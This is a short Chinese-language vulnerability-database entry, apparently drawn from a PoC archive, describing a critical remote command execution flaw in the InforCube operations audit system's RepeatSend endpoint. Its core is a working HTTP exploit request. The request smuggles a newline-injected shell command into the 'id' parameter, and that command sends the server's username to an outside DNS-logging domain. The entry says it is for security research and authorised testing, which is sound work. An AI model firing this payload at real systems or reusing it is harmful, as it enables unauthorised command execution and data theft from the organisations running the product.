---
title: InforCube运维管理审计系统 repeatsend 远程命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: ''
product: InforCube运维管理审计系统
published: '2024-07-09 19:43:14'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/93020140-fbab-43d2-ad1f-6239a0c25dc2
biupoc_url: https://poc.biu.life/ti/TSa2Uyh7rhDkAx8luuLTvNlnhDKpllY5W8TvF-WgxO5Vxe12kizijHHnU3Rw3eCsgygVRgLwHNb-8WfTeTFORz1_1g-YtRmLV8RcYG0R0_Ob1igwbwmu9RgDHpp8HUlp
references:
- https://stack.chaitin.com/vuldb/detail/93020140-fbab-43d2-ad1f-6239a0c25dc2
---

# InforCube运维管理审计系统 repeatsend 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TSa2Uyh7rhDkAx8luuLTvNlnhDKpllY5W8TvF-WgxO5Vxe12kizijHHnU3Rw3eCsgygVRgLwHNb-8WfTeTFORz1_1g-YtRmLV8RcYG0R0_Ob1igwbwmu9RgDHpp8HUlp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：InforCube运维管理审计系统
- **收录日期**：2024-07-09 19:43:14
- **PoC 状态**：Public

## 描述

远程命令执行漏洞是指攻击者通过构造特定的请求，使得服务器端执行非预期的命令，从而可能导致未授权的数据访问、权限提升、服务中断等严重后果。这种漏洞通常由于应用程序对用户输入的验证不充分或者对外部命令调用缺乏必要的安全控制而产生。

## PoC

```http
POST /emailapply/RepeatSend HTTP/1.1
Host: your-ip
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0
Content-Type: application/x-www-form-urlencoded
 
id='%0aping `whoami`.rksghqxnbe.dgrh3.cn%0a'
```

独立文件：[`pocs/2024/2024_inforcube运维管理审计系统-repeatsend-远程命令执行漏洞.http`](../../pocs/2024/2024_inforcube运维管理审计系统-repeatsend-远程命令执行漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/93020140-fbab-43d2-ad1f-6239a0c25dc2
